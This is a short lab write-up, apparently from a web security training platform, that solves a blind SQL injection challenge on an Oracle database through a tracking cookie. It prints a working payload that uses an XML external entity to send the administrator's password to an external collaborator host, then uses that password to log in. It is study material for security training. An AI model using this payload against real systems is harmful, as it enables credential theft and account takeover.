---
topic: SQL injection
level: Practitioner
time_spent: 20 min
date: 30th Nov ,2026
Database type: Oracle
---
**Vulnerability:** 
This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.

**Payload:**
```
' ||(SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'east9d1durie4xo7wl3dpt87hynqbgz5.oastify.com"> %remote;]>'),'/l') FROM dual)--
```

- A before this gives us the internal server error due to the character limit so we encode it.

![](Blind%20SQL%20injection%20with%20out-of-band%20data%20exfiltration.md_Attachments/-20261130.png)

- This is the burp collaborator payload which it gave us: 
```
east9d1durie4xo7wl3dpt87hynqbgz5.oastify.com
```

- After we send the request and it shows the 200 OK then we poll in the collaborator and we receive this : 

![](Blind%20SQL%20injection%20with%20out-of-band%20data%20exfiltration.md_Attachments/-20261130-1.png)

- This contains the password of the administrator as we mentioned in the query and then we use it to login to the account.

![](Blind%20SQL%20injection%20with%20out-of-band%20data%20exfiltration.md_Attachments/-20261130-2.png)